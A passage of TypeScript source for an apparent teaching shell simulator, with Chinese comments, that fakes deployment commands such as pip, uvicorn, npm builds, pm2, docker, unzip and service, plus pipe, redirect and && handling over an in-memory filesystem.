    makeFile(state.linuxFs!, `${venvBin}/pip`, pipStub, owner, owner, 0o755);
    makeSymlink(state.linuxFs!, `${venvBin}/pip3`, "pip", owner, owner);
    if (pkgs.includes("uvicorn")) {
      const uvStub = "#!/srv/.venv/bin/python\n# -*- coding: utf-8 -*-\nimport re\nimport sys\nfrom uvicorn.main import main\n\nif __name__ == '__main__':\n    sys.argv[0] = re.sub(r'(-script\\.pyw?|\\.exe)?$', '', sys.argv[0])\n    sys.exit(main())\n";
      makeFile(state.linuxFs!, `${venvBin}/uvicorn`, uvStub, owner, owner, 0o755);
    }
    lines.push(ok(`Successfully installed ${pkgs.slice(0, 8).join(" ")}`));
    return result(state, lines, `装好了 ${pkgs.length} 个依赖`, "build", "pip-install");
  }
  if (tool === "-m" && args[1] === "uvicorn") return runUvicorn(state, actual, background);
  if (tool === "-m" && args[1] === "http.server") {
    return result(state, [info("Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...")], "（教学模拟：没有真的起 HTTP 服务）", "terminal", "python");
  }
  if (/\.py$/.test(tool)) {
    const abs = resolvePath(state.cwd, tool, home);
    if (!getNode(state.linuxFs!, abs, home)) return result(state, [err(`python3: can't open file '${tool}': [Errno 2] No such file or directory`)], "脚本不在", "terminal", "error");
    return result(state, [{ text: `(python script ${tool} ran)` }], "跑了脚本", "terminal", "python");
  }
  return result(state, [err("python3: unknown option or module")], "只支持 venv / pip / uvicorn 这几个常用用法", "terminal", "error");
}

function runUvicorn(state: ShellState, actual: string, background: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const home = deployHomeOf(state);
  const appRef = args.find((a) => /^[A-Za-z_][\w.]*:[A-Za-z_]\w*$/.test(a)) || "app.main:app";
  const modulePath = appRef.split(":")[0];
  const rel = modulePath.replace(/\./g, "/") + ".py";
  const node = getNode(state.linuxFs!, resolvePath(state.cwd, rel, home), home);
  if (!node) {
    return result(state, [err(`ERROR:    Error loading ASGI app. Could not import module "${modulePath}".`)], `找不到模块 ${modulePath}（${rel} 不存在）`, "build", "error");
  }
  const apps = deployAppMap(state);
  const unit = findDeployApp(state, "ops-chat")?.unit || "ops-chat";
  const app = apps[unit] || {
    unit, dir: state.cwd, kind: "systemd", start: `uvicorn ${appRef} --host 0.0.0.0 --port 8000`,
    lang: "python", health: "/healthz", routes: ["/api/chat"], logFile: `/var/log/apps/${unit}.log`, status: "Stopped",
  };
  app.lang = "python";
  apps[unit] = app;
  const res = deployStartApp(state, app, null);
  if (!res.ok) return result(state, res.lines.map((l) => ({ ...l, tone: "error" as const })), `${unit} 起不来（看日志）`, "error", "error");
  if (background) return result(state, [{ text: `[1] ${res.pid}` }], `后台起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
  return result(state, res.lines, `起了 ${unit}：uvicorn 听在 ${res.port}`, "services", "app-start");
}

/* ─── 前端构建：npm / pnpm / node ─────────────────────────────── */

function deployPackageJson(state: ShellState, dir: string): Record<string, unknown> | null {
  const raw = deployReadText(state, dir, "package.json");
  if (!raw) return null;
  try {
    return JSON.parse(raw) as Record<string, unknown>;
  } catch {
    return null;
  }
}

function deployFrameworkOf(pkg: Record<string, unknown>): "next" | "nuxt" | "vite" {
  const deps = { ...(pkg.dependencies as Record<string, string> || {}), ...(pkg.devDependencies as Record<string, string> || {}) };
  const names = Object.keys(deps);
  if (names.includes("next")) return "next";
  if (names.includes("nuxt")) return "nuxt";
  return "vite";
}

function deployHash(seed: string): string {
  let h = 7;
  for (const ch of seed) h = (h * 31 + ch.charCodeAt(0)) % 2176782336;
  return h.toString(36).padStart(8, "x").slice(0, 8);
}

function runNodeTool(state: ShellState, actual: string, background: boolean): CommandResult {
  const { cmd, args } = deployParse(state, actual);
  const sub = args[0] || "";
  const home = deployHomeOf(state);
  const owner = getLinuxUser(state).name;
  const pkg = deployPackageJson(state, state.cwd);
  const isPnpm = cmd === "pnpm" || cmd === "yarn";

  if (cmd === "node") {
    const script = args.find((a) => !a.startsWith("-"));
    if (!script) return result(state, [err("node: no script specified")], "node 后面要跟入口文件", "terminal", "error");
    const abs = resolvePath(state.cwd, script, home);
    if (!getNode(state.linuxFs!, abs, home)) {
      return result(state, [err(`node:internal/modules/cjs/loader:1145`), err(`  throw err;`), err(`Error: Cannot find module '${abs}'`)], `${script} 不存在（是不是还没 build）`, "build", "error");
    }
    const apps = deployAppMap(state);
    const unit = findDeployApp(state, "ops-web")?.unit || basename(state.cwd);
    const app = apps[unit] || {
      unit, dir: state.cwd, kind: "systemd", start: `node ${script}`,
      lang: "node", port: 3000, health: "/api/health", routes: ["/", "/_next/static/"], logFile: `/var/log/apps/${unit}.log`, status: "Stopped",
    };
    app.lang = "node";
    apps[unit] = app;
    const res = deployStartApp(state, app, null);
    if (!res.ok) return result(state, res.lines.map((l) => ({ ...l, tone: "error" as const })), `${unit} 起不来`, "error", "error");
    if (background) return result(state, [{ text: `[1] ${res.pid}` }], `后台起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
    return result(state, res.lines, `起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
  }

  if (["ci", "install", "i", "add"].includes(sub)) {
    if (!pkg) {
      return result(state, [
        err("npm error code ENOENT"),
        err("npm error syscall open"),
        err("npm error path " + state.cwd + "/package.json"),
        err("npm error errno -2"),
        err("npm error enoent Could not read package.json"),
      ], "当前目录没有 package.json", "terminal", "error");
    }
    const deps = { ...(pkg.dependencies as Record<string, string> || {}), ...(pkg.devDependencies as Record<string, string> || {}) };
    const names = Object.keys(deps);
    makeDirs(state.linuxFs!, `${state.cwd}/node_modules`, owner, owner, 0o755);
    for (const name of names) {
      const dir = `${state.cwd}/node_modules/${name}`;
      makeDirs(state.linuxFs!, dir, owner, owner, 0o755);
      makeFile(state.linuxFs!, `${dir}/package.json`, `{\n  "name": "${name}",\n  "version": "1.0.0"\n}\n`, owner, owner, 0o644);
    }
    makeFile(state.linuxFs!, `${state.cwd}/node_modules/.package-lock.json`, `{\n  "name": "${pkg.name || "app"}",\n  "lockfileVersion": 3\n}\n`, owner, owner, 0o644);
    const count = names.length * 12 + 7;
    const lines: ShellLine[] = [];
    if (isPnpm) {
      lines.push({ text: "Progress: resolved " + count + ", reused " + count + ", downloaded 0, added " + count + ", done" });
      lines.push({ text: "Packages: +" + count });
      lines.push(ok("Done in 8.4s using pnpm v9.7.0"));
    } else {
      lines.push({ text: `added ${count} packages, and audited ${count + 1} packages in 9s` });
      lines.push({ text: "" });
      lines.push({ text: `${Math.round(count / 4)} packages are looking for funding` });
      lines.push({ text: "  run `npm fund` for details" });
      lines.push({ text: "" });
      lines.push({ text: "found 0 vulnerabilities" });
    }
    return result(state, lines, `装好了 node_modules（${names.length} 个直接依赖）`, "build", "npm-install");
  }

  if (["run", "run-script", "build", "start", "dev"].includes(sub) || sub === "") {
    const script = sub === "run" || sub === "run-script" ? (args[1] || "build") : sub === "" ? "build" : sub;
    if (!pkg) return result(state, [err("npm error code ENOENT"), err("npm error enoent Could not read package.json")], "当前目录没有 package.json", "terminal", "error");
    const scripts = (pkg.scripts as Record<string, string>) || {};
    if (!scripts[script]) {
      return result(state, [err(`npm error Missing script: "${script}"`), { text: "" }, err("npm error To see a list of scripts, run:"), err(`npm error   npm run`)], `package.json 里没有 ${script} 脚本`, "terminal", "error");
    }
    if (!getNode(state.linuxFs!, `${state.cwd}/node_modules`, home)) {
      const bin = deployFrameworkOf(pkg) === "vite" ? "vite" : deployFrameworkOf(pkg) === "next" ? "next" : "nuxi";
      return result(state, [err(`sh: 1: ${bin}: not found`)], "依赖还没装：先 npm ci", "build", "error");
    }
    const fw = deployFrameworkOf(pkg);
    const lines: ShellLine[] = [];
    if (script === "build") {
      if (fw === "next") {
        const hash = deployHash(state.cwd + "next");
        lines.push({ text: "   ▲ Next.js 16.3.4" });
        lines.push({ text: "" });
        lines.push({ text: "   Creating an optimized production build ..." });
        lines.push(ok(" ✓ Compiled successfully"));
        lines.push({ text: " ✓ Collecting page data" });
        lines.push({ text: " ✓ Generating static pages (4/4)" });
        lines.push({ text: " ✓ Finalizing page optimization" });
        lines.push({ text: "" });
        lines.push({ text: "Route (app)                              Size     First Load JS" });
        lines.push({ text: "┌ ○ /                                    1.2 kB          102 kB" });
        lines.push({ text: "└ ○ /_not-found                          852 B            99 kB" });
        lines.push({ text: "+ First Load JS shared by all            99.2 kB" });
        makeDirs(state.linuxFs!, `${state.cwd}/.next/server/app`, owner, owner, 0o755);
        makeDirs(state.linuxFs!, `${state.cwd}/.next/static/chunks`, owner, owner, 0o755);
        makeDirs(state.linuxFs!, `${state.cwd}/.next/static/css`, owner, owner, 0o755);
        makeDirs(state.linuxFs!, `${state.cwd}/.next/standalone/.next/server/app`, owner, owner, 0o755);
        makeFile(state.linuxFs!, `${state.cwd}/.next/BUILD_ID`, hash + "\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/.next/static/chunks/main-app-${hash}.js`, `(self.webpackChunk=self.webpackChunk||[]).push([["main-app"],{}]);\n`, owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/.next/static/css/${hash}.css`, "body{margin:0;font-family:system-ui}\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/.next/server/app/page.js`, "module.exports={}\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/.next/standalone/server.js`, "const {startServer}=require('next/dist/server/lib/start-server');\nstartServer({dir:__dirname,port:process.env.PORT||3000});\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/.next/standalone/.next/server/app/page.js`, "module.exports={}\n", owner, owner, 0o644);
        lines.push({ text: "" });
        lines.push(ok(" ✓ Build complete. Output is in .next/ (a standalone deploy needs .next/standalone + .next/static + public)"));
      } else if (fw === "nuxt") {
        lines.push({ text: "Nuxt 3.13.0 with Nitro 2.9.6" });
        lines.push({ text: "ℹ Building client bundle" });
        lines.push(ok("✔ Client built in 5.4s"));
        lines.push({ text: "ℹ Building server bundle" });
        lines.push(ok("✔ Server built in 2.1s"));
        lines.push(ok("✔ You can preview this build using node .output/server/index.mjs"));
        makeDirs(state.linuxFs!, `${state.cwd}/.output/server`, owner, owner, 0o755);
        makeDirs(state.linuxFs!, `${state.cwd}/.output/public/_nuxt`, owner, owner, 0o755);
        makeFile(state.linuxFs!, `${state.cwd}/.output/server/index.mjs`, "import { Server } from 'node:http';\nexport default {};\n", owner, owner, 0o755);
        makeFile(state.linuxFs!, `${state.cwd}/.output/public/index.html`, "<!DOCTYPE html><html><head><title>Ops Nuxt</title></head><body><div id=\"__nuxt\">Ops Nuxt</div></body></html>\n", owner, owner, 0o644);
        const hash = deployHash(state.cwd + "nuxt");
        makeFile(state.linuxFs!, `${state.cwd}/.output/public/_nuxt/entry.${hash}.js`, "console.log('nuxt entry');\n", owner, owner, 0o644);
      } else {
        const hash = deployHash(state.cwd + "vite");
        // 子目录部署（Vue 放在 /admin/ 下）靠的就是 vite.config 里的 base：
        // 构建出来的 index.html 会去要 <base>/assets/...，nginx 的 alias 少一个斜杠就全 404
        const viteConf = deployReadText(state, state.cwd, "vite.config.js") || deployReadText(state, state.cwd, "vite.config.ts") || "";
        const baseRaw = /base\s*:\s*['"]([^'"]+)['"]/.exec(viteConf)?.[1] || "/";
        const base = baseRaw === "/" ? "/" : baseRaw.replace(/\/?$/, "/");
        lines.push({ text: "vite v5.4.2 building for production..." });
        lines.push(ok("✓ 34 modules transformed."));
        lines.push({ text: "dist/index.html                   0.46 kB │ gzip:  0.30 kB" });
        lines.push({ text: `dist/assets/index-${hash}.css    1.42 kB │ gzip:  0.66 kB` });
        lines.push({ text: `dist/assets/index-${hash}.js   142.33 kB │ gzip: 46.01 kB` });
        if (base !== "/") lines.push({ text: `asset prefix baked into dist/index.html: ${base}assets/ (base in vite.config)` });
        lines.push(ok("✓ built in 2.31s"));
        makeDirs(state.linuxFs!, `${state.cwd}/dist/assets`, owner, owner, 0o755);
        makeFile(state.linuxFs!, `${state.cwd}/dist/index.html`, "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>Ops Console</title><script type=\"module\" crossorigin src=\"" + base + "assets/index-" + hash + ".js\"></script></head><body><div id=\"root\"></div></body></html>\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/dist/assets/index-${hash}.js`, "console.log('ops console build');\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/dist/assets/index-${hash}.css`, ":root{color-scheme:light}\n", owner, owner, 0o644);
        makeFile(state.linuxFs!, `${state.cwd}/dist/favicon.ico`, "\u0000\u0000\u0001\u0000", owner, owner, 0o644);
      }
      return result(state, lines, `前端构建完成（${fw}）`, "build", "frontend-build");
    }
    // npm start / npm run start：把带 start 脚本的项目真的起起来
    const unit = findDeployApp(state, "ops-web")?.unit || basename(state.cwd);
    const apps = deployAppMap(state);
    const app = apps[unit] || {
      unit, dir: state.cwd, kind: "systemd", start: `${cmd} run ${script}`,
      lang: "node", port: 3000, health: "/api/health", routes: ["/", "/_next/static/"], logFile: `/var/log/apps/${unit}.log`, status: "Stopped",
    };
    app.lang = "node";
    apps[unit] = app;
    const res = deployStartApp(state, app, null);
    if (!res.ok) return result(state, res.lines.map((l) => ({ ...l, tone: "error" as const })), `${unit} 起不来`, "error", "error");
    if (background) return result(state, [{ text: `[1] ${res.pid}` }], `后台起了 ${unit}`, "services", "app-start");
    return result(state, res.lines, `起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
  }
  return result(state, [err(`${cmd}: unknown command: ${sub}`)], `${cmd} 子命令没认出来`, "terminal", "error");
}

/* ─── pm2 ─────────────────────────────────────────────────────── */

function runPm2(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const home = deployHomeOf(state);
  const sub = args[0] || "list";
  const apps = deployAppMap(state);
  const listTable = (): ShellLine[] => {
    const running = Object.values(apps).filter((a) => a.kind === "pm2");
    const rows = running.map((a) => `│ ${a.pid || 0}  │ ${deployUnitKey(a.unit).padEnd(12)} │ fork    │ ${a.status === "Running" ? "online" : a.status === "Failed" ? "errored" : "stopped"}  │ ${a.pid ? "12" : "0"} │ 82.4mb │ 0%   │`);
    return [
      { text: "┌────┬────────────┬─────────┬─────────┬──────┬────────┬──────┐" },
      { text: "│ id │ name       │ mode    │ status  │ ↺    │ cpu    │ mem  │" },
      { text: "├────┼────────────┼─────────┼─────────┼──────┼────────┼──────┤" },
      ...(rows.length ? rows.map((r) => ({ text: r })) : [{ text: "│    │ (no pm2 apps yet)                                    │" }]),
      { text: "└────┴────────────┴─────────┴─────────┴──────┴────────┴──────┘" },
    ];
  };
  if (sub === "list" || sub === "ls" || sub === "status") {
    return result(state, listTable(), "看了 pm2 管的进程", "services", "pm2-list");
  }
  if (sub === "start") {
    const target = args.find((a) => !a.startsWith("-") && a !== "start") || "";
    // pm2 start .next/standalone/server.js --name ops-web：裸脚本启动（Next standalone 最常见的起法）
    if (target && !target.endsWith(".config.js") && !target.endsWith(".json")) {
      const scriptPath = resolvePath(state.cwd, target, home);
      if (!getNode(state.linuxFs!, scriptPath, home)) {
        return result(state, [err(`[PM2][ERROR] Script not found: ${scriptPath}`)], `${target} 不存在（是不是还没 build）`, "build", "error");
      }
      const nameIdx = args.findIndex((a) => a === "--name" || a === "-n");
      const unit = (nameIdx >= 0 ? args[nameIdx + 1] : "") || basename(target).replace(/\.(m?js|cjs)$/, "");
      const existing = findDeployApp(state, unit);
      const app: DeployApp = existing || {
        unit,
        dir: dirname(scriptPath),
        kind: "pm2",
        start: `pm2 start ${scriptPath} --name ${unit}`,
        lang: "node",
        // Next standalone 没给 PORT 时自己就听 3000（server.js 里 process.env.PORT || 3000）
        port: 3000,
        health: "/api/health",
        routes: ["/", "/_next/static/"],
        logFile: `/home/deploy/.pm2/logs/${unit}-out.log`,
        status: "Stopped",
      };
      app.kind = "pm2";
      app.lang = "node";
      app.dir = dirname(scriptPath);
      // 存的是解析出来的绝对路径：pm2 启动时按当时的 cwd 把脚本定位好记下来，
      // 之后再从别的目录看它，指的还是同一个文件
      app.start = `pm2 start ${scriptPath} --name ${unit}`;
      apps[unit] = app;
      const res = deployStartApp(state, app, null);
      if (!res.ok) {
        return result(state, [err(`[PM2][ERROR] Script failed to start: ${res.logLines[0] || "unknown error"}`)], `${unit} 起不来`, "error", "error");
      }
      return result(state, [...listTable(), { text: "Use `pm2 show <id|name>` to get more details about an app" }], `pm2 起了 ${unit}（端口 ${res.port}）`, "services", "pm2-start");
    }
    if (target.endsWith(".config.js") || target.endsWith(".json")) {
      const text = deployReadText(state, state.cwd, target);
      if (!text) return result(state, [err(`[PM2][ERROR] File ${target} not found`)], "生态配置文件不在", "terminal", "error");
      const names = [...text.matchAll(/name:\s*['"]([^'"]+)['"]/g)].map((m) => m[1]);
      const scripts = [...text.matchAll(/script:\s*['"]([^'"]+)['"]/g)].map((m) => m[1]);
      const ports = [...text.matchAll(/PORT:\s*['"]?(\d+)/g)].map((m) => Number(m[1]));
      const lines: ShellLine[] = [];
      names.forEach((name, i) => {
        const script = scripts[i] || "server.js";
        const app: DeployApp = apps[name] || {
          unit: name, dir: state.cwd, kind: "pm2", start: `pm2 start ${target} --name ${name}`,
          lang: "node", port: ports[i], health: "/api/health", routes: ["/", "/_next/static/"],
          logFile: `/home/deploy/.pm2/logs/${name}-out.log`, status: "Stopped",
        };
        app.kind = "pm2";
        app.lang = "node";
        if (ports[i]) app.port = ports[i];
        apps[name] = app;
        void script;
        const res = deployStartApp(state, app, null);
        if (res.ok) {
          lines.push({ text: "┌────┬────────────┬─────────┬─────────┬──────┬────────┬──────┐" });
          lines.push({ text: "│ id │ name       │ mode    │ status  │ ↺    │ cpu    │ mem  │" });
          lines.push({ text: "├────┼────────────┼─────────┼─────────┼──────┼────────┼──────┤" });
          lines.push({ text: `│ ${lines.length}  │ ${name.padEnd(10)} │ fork    │ online  │ 0    │ 0%     │ 82.4mb │` });
          lines.push({ text: "└────┴────────────┴─────────┴─────────┴──────┴────────┴──────┘" });
        } else {
          lines.push(err(`[PM2][ERROR] Script failed to start: ${res.logLines[0] || "unknown error"}`));
        }
      });
      if (!names.length) lines.push(err("[PM2][ERROR] ecosystem 里没解析出应用"));
      lines.push({ text: "Use `pm2 show <id|name>` to get more details about an app" });
      return result(state, lines, `按 ecosystem 起了 ${names.length} 个应用`, "services", "pm2-start");
    }
    return result(state, [err(`[PM2][ERROR] Script not found: ${target || "(none)"}`)], "pm2 start 要指定脚本或 ecosystem 文件", "terminal", "error");
  }
  if (sub === "save") {
    makeDirs(state.linuxFs!, "/home/deploy/.pm2", "deploy", "deploy", 0o755);
    makeFile(state.linuxFs!, "/home/deploy/.pm2/dump.pm2", JSON.stringify(Object.values(apps).filter((a) => a.kind === "pm2").map((a) => ({ name: a.unit, port: a.port })), null, 2), "deploy", "deploy", 0o644);
    return result(state, [ok("[PM2] Saving current process list..."), ok("[PM2] Successfully saved in /home/deploy/.pm2/dump.pm2")], "把当前进程列表存下来了（重启后 pm2 resurrect 能拉回来）", "services", "pm2-save");
  }
  if (sub === "startup") {
    return result(state, [{ text: "[PM2] To setup the Startup Script, copy/paste the following command:" }, { text: "sudo env PATH=$PATH:/usr/bin /usr/local/bin/pm2 startup systemd -u deploy --hp /home/deploy" }], "给出了设置开机自启的命令", "services", "pm2-startup");
  }
  if (sub === "restart" || sub === "reload" || sub === "stop" || sub === "delete") {
    const name = args.find((a) => !a.startsWith("-") && a !== sub) || "all";
    const targets = name === "all" ? Object.values(apps).filter((a) => a.kind === "pm2") : [findDeployApp(state, name)].filter(Boolean) as DeployApp[];
    if (!targets.length) return result(state, [err(`[PM2][ERROR] Process ${name} not found`)], `pm2 里没有 ${name}`, "terminal", "error");
    for (const app of targets) {
      if (sub === "stop" || sub === "delete") deployStopApp(state, app);
      else {
        if (app.status === "Running") deployStopApp(state, app);
        deployStartApp(state, app, null);
      }
    }
    return result(state, [...listTable(), ok(`[PM2] Applied action ${sub} on ${name}`) ], `${sub} 了 ${name}`, "services", "pm2-action");
  }
  if (sub === "logs") {
    const name = args.find((a) => !a.startsWith("-") && a !== "logs");
    const app = name ? findDeployApp(state, name) : Object.values(apps)[0];
    if (!app) return result(state, [err("[PM2][ERROR] No process to show logs for")], "没有可看的日志", "terminal", "error");
    const lines: ShellLine[] = deployJournalLines(state, app, 12, false).map((t) => ({ text: t }));
    lines.push({ text: "Press Ctrl+C to quit (pm2 logs -f)", tone: "warn" });
    return result(state, lines, `看了 ${deployUnitKey(app.unit)} 的 pm2 日志`, "logs", "pm2-logs");
  }
  if (sub === "describe" || sub === "show") {
    const name = args.find((a) => !a.startsWith("-") && a !== sub) || "";
    const app = findDeployApp(state, name);
    if (!app) return result(state, [err(`[PM2][ERROR] Process ${name} not found`)], "没有这个应用", "terminal", "error");
    return result(state, [
      { text: `Describing process with id - name ${deployUnitKey(app.unit)}` },
      { text: `│ status            │ ${app.status === "Running" ? "online" : "stopped"}` },
      { text: `│ script path       │ ${app.start}` },
      { text: `│ exec cwd          │ ${app.dir}` },
      { text: `│ port              │ ${app.port || "-"}` },
      { text: `│ pid               │ ${app.pid || "-"}` },
    ], `看了 ${name} 的详情`, "services", "pm2-show");
  }
  return result(state, [err(`[PM2][ERROR] Unknown command: ${sub}`)], "pm2 子命令没认出来", "terminal", "error");
}

/* ─── docker：直接复用 Docker 引擎，只补一件事 —— 端口真的映射出来 ── */

function deployDocker(state: ShellState, actual: string, background: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const sub = args[0] || "";
  const nameArg = (idx = 0) => args.filter((a) => !a.startsWith("-"))[idx] || "";
  const containerName = nameArg(1);
  const before = containerName ? state.containers?.[containerName]?.ports : undefined;
  const res = executeDocker(actual, state);
  void background;
  const failed = res.lines.some((l) => l.tone === "error");
  if (failed) return res;
  if (sub === "run" && args.includes("-d")) {
    const pIdx = args.findIndex((a) => a === "-p" || a === "--publish");
    const spec = pIdx >= 0 ? args[pIdx + 1] : null;
    if (spec) {
      const m = /^(\d+):(\d+)$/.exec(spec);
      const hostPort = m ? Number(m[1]) : null;
      if (hostPort && !(state.listeners || []).some((l) => l.port === hostPort)) {
        state.listeners = [...(state.listeners || []), { proto: "tcp", bind: "0.0.0.0", port: hostPort, process: "docker-proxy", pid: 3411, fd: 8 }];
        res.lines = [...res.lines, { text: `-p ${spec}` }];
      }
    }
  }
  if ((sub === "stop" || sub === "rm") && before) {
    const hostPort = Number(before.split(":")[0]);
    if (hostPort) state.listeners = (state.listeners || []).filter((l) => l.port !== hostPort);
  }
  return res;
}

/* ─── unzip（教学模拟：只认我们自己的归档格式） ────────────────── */

function runUnzip(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const home = deployHomeOf(state);
  const file = args.find((a) => !a.startsWith("-"));
  if (!file) return result(state, [{ text: "UnZip 6.00 of 20 April 2009, by Debian. Original by Info-ZIP." }, err("usage: unzip [-d DIR] FILE")], "unzip 后面要跟归档文件", "terminal", "error");
  const node = getNode(state.linuxFs!, resolvePath(state.cwd, file, home), home);
  if (!node || node.type !== "file") {
    return result(state, [err(`unzip:  cannot find or open ${file}, ${file}.zip or ${file}.ZIP.`)], `${file} 不存在`, "terminal", "error");
  }
  const members = node.payload?.children ? [...node.payload.children.keys()] : [];
  if (!members.length) {
    return result(state, [err(`Archive:  ${file}`), err("  skipping: unsupported compression method (teaching simulator only unpacks archives created here)")], "这个归档不是模拟器打的包，解不开", "terminal", "error");
  }
  const lines: ShellLine[] = [{ text: `Archive:  ${file}` }];
  for (const m of members) lines.push({ text: `  inflating: ${m}` });
  return result(state, lines, `解开了 ${file}`, "filesystem", "unzip");
}

/* ─── 直接跑一个二进制：./bin/ops-api ─────────────────────────── */

function runDeployBinary(state: ShellState, actual: string, background: boolean, isRoot: boolean): CommandResult {
  const home = deployHomeOf(state);
  const prog = actual.split(/\s+/)[0];
  const abs = resolvePath(state.cwd, prog, home);
  const node = getNode(state.linuxFs!, abs, home);
  if (!node || node.type !== "file") {
    return result(state, [err(`bash: ${prog}: No such file or directory`)], `${prog} 不存在（先 go build 出产物）`, "terminal", "error");
  }
  if (!isRoot && !access(node, getLinuxUser(state), "exec")) {
    return result(state, [err(`bash: ${prog}: Permission denied`)], "没有执行权限（chmod +x）", "permissions", "error");
  }
  const apps = deployAppMap(state);
  const existing = Object.values(apps).find((a) => a.start.includes(prog) || a.dir === state.cwd && basename(a.start.split(/\s+/)[0]) === basename(prog));
  const unit = existing ? deployUnitKey(existing.unit) : basename(prog).replace(/\.(js|mjs)$/, "");
  const app: DeployApp = existing || {
    unit, dir: state.cwd, kind: "systemd", start: prog,
    lang: /\.(js|mjs)$/.test(prog) ? "node" : "go",
    health: "/healthz", logFile: `/var/log/apps/${unit}.log`, status: "Stopped",
  };
  apps[unit] = app;
  const res = deployStartApp(state, app, null);
  if (!res.ok) return result(state, res.lines.map((l) => ({ ...l, tone: "error" as const })), `${unit} 没起来`, "error", "error");
  if (background) {
    const lines: ShellLine[] = [{ text: `[1] ${res.pid}` }];
    const root = state.linuxFs!;
    makeFile(root, resolvePath(state.cwd, "nohup.out", home), "", getLinuxUser(state).name, getLinuxUser(state).name, 0o644);
    lines.push({ text: "nohup: ignoring input and appending output to 'nohup.out'" });
    return result(state, lines, `后台起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
  }
  return result(state, res.lines, `起了 ${unit}（端口 ${res.port}）`, "services", "app-start");
}

/* ─── service（SysV 门面，最后还是落到 systemctl） ─────────────── */

function runService(state: ShellState, actual: string, isRoot: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  if (!args.length) return result(state, [err("Usage: service < option > | --status-all | [ service_name [ command | --full-restart ] ]")], "service 后面要跟服务名", "terminal", "error");
  const [name, op = "status"] = args;
  const mapped = op === "reload" ? "reload" : op === "full-restart" ? "restart" : op;
  const res = runSystemctl(state, `systemctl ${mapped} ${name}`, isRoot);
  return { ...res, effect: `用 service 命令${mapped}了 ${name}`, action: "service" };
}

/* ─── 部署平台的命令路由 ──────────────────────────────────────── */

function executeDeploy(raw: string, state: ShellState): CommandResult {
  const command = raw.trim();
  if (command.includes("&&")) return executeDeployChain(command, state);
  return deployOne(command, state);
}

/**
 * 管道在部署层也要能用：`ps aux | grep ops-api`、`ss -lntp | grep 8080`、
 * `journalctl -u ops-api | tail -20` —— 排障时最常用的就是这几条。
 * 第一段可能是部署动词（ps/ss/curl/docker…），后面几段全是纯文本处理，
 * 所以第一段交给 deployOne，剩下的直接复用 Linux 引擎那套 pipeStage。
 */
function executeDeployPipe(raw: string, state: ShellState): CommandResult {
  const segments = raw.split("|").map((s) => s.trim());
  if (segments.some((s) => !s)) {
    return result(state, [err("bash: syntax error near unexpected token `|'")], "管道语法错误", "terminal", "error");
  }
  const home = deployHomeOf(state);
  const env: PipeEnv = { root: state.linuxFs!, state, effectiveUser: getLinuxUser(state), home };
  const head = deployOne(segments[0], state);
  if (head.lines.some((l) => l.tone === "error")) return head;
  // 有些命令（ps / ss）是「一次把整张表打出来」的一行文本，里面自带换行 ——
  // 不摊开的话 `ps aux | grep X` 会把整张表当成一行、匹配上就整张漏下去，等于没过滤
  let stream: TextStream = head.lines.flatMap((l) => l.text.split("\n"));
  let action = "pipe";
  for (const segment of segments.slice(1)) {
    const stage = pipeStage(segment, stream, env);
    if ("error" in stage) {
      return result(state, [...head.lines, stage.error], `管道在 ${segment.split(/\s+/)[0]} 这一步停下来`, "terminal", "error");
    }
    stream = stage.lines;
    action = stage.action;
  }
  return result(
    state,
    stream.map((text): ShellLine => ({
      text,
      // grep 命中的 error 行是日志内容，不是「命令敲错了」——用 alert
      tone: /error/i.test(text) ? "alert" : "normal",
    })),
    `用管道串了 ${segments.length} 步：${segments.join("  →  ")}`,
    "terminal",
    action,
  );
}

/**
 * 重定向：`curl -s localhost/ > /tmp/health.txt`（排障时留证据）、`ss -lntp >> port.txt`。
 * 只处理最外层那一个 > / >>，左边照旧交给 deployOne —— 所以 `a | b > f` 写进去的是管道的结果。
 */
function executeDeployRedirect(raw: string, state: ShellState): CommandResult {
  const m = /^(.*?)\s(>>|>)\s*(\S+)$/.exec(raw);
  if (!m) return deployOneNoRedirect(raw, state);
  const left = deployOneNoRedirect(m[1].trim(), state);
  if (left.lines.some((l) => l.tone === "error")) return left;
  const target = m[3].replace(/^['"]|['"]$/g, "");
  if (target === "/dev/null") return result(state, [], "把输出丢进了 /dev/null", left.focus, "redirect");
  const home = deployHomeOf(state);
  const root = state.linuxFs!;
  const user = getLinuxUser(state);
  const abs = resolvePath(state.cwd, target, home);
  const parent = getParentNode(root, abs);
  if (!parent) return result(state, left.lines.concat([err(`${target}: No such file or directory`)]), "目标目录不存在", "file", "error");
  if (!canWrite(parent.parent, user)) return result(state, left.lines.concat([err(`${target}: Permission denied`)]), "权限不足", "permissions", "error");
  const text = left.lines.map((l) => l.text).join("\n") + "\n";
  const existing = getNode(root, abs, home);
  if (existing && existing.type === "file" && m[2] === ">>") {
    existing.content = (existing.content || "") + text;
    existing.size = existing.content.length;
    existing.modified = new Date();
  } else if (existing && existing.type === "file") {
    existing.content = text;
    existing.size = text.length;
    existing.modified = new Date();
  } else {
    makeFile(root, abs, text, user.name, user.groups[0] || user.name, 0o644);
  }
  return result(state, [], `把 ${m[1].trim()} 的输出${m[2] === ">>" ? "追加" : "写"}进了 ${target}`, left.focus, "redirect");
}

function deployOneNoRedirect(command: string, state: ShellState): CommandResult {
  if (command.includes("|")) return executeDeployPipe(command, state);
  return deployOne(command, state);
}

function executeDeployChain(raw: string, state: ShellState): CommandResult {
  const parts = raw.split("&&").map((s) => s.trim()).filter(Boolean);
  const lines: ShellLine[] = [];
  let effect = "按顺序执行了多条命令";
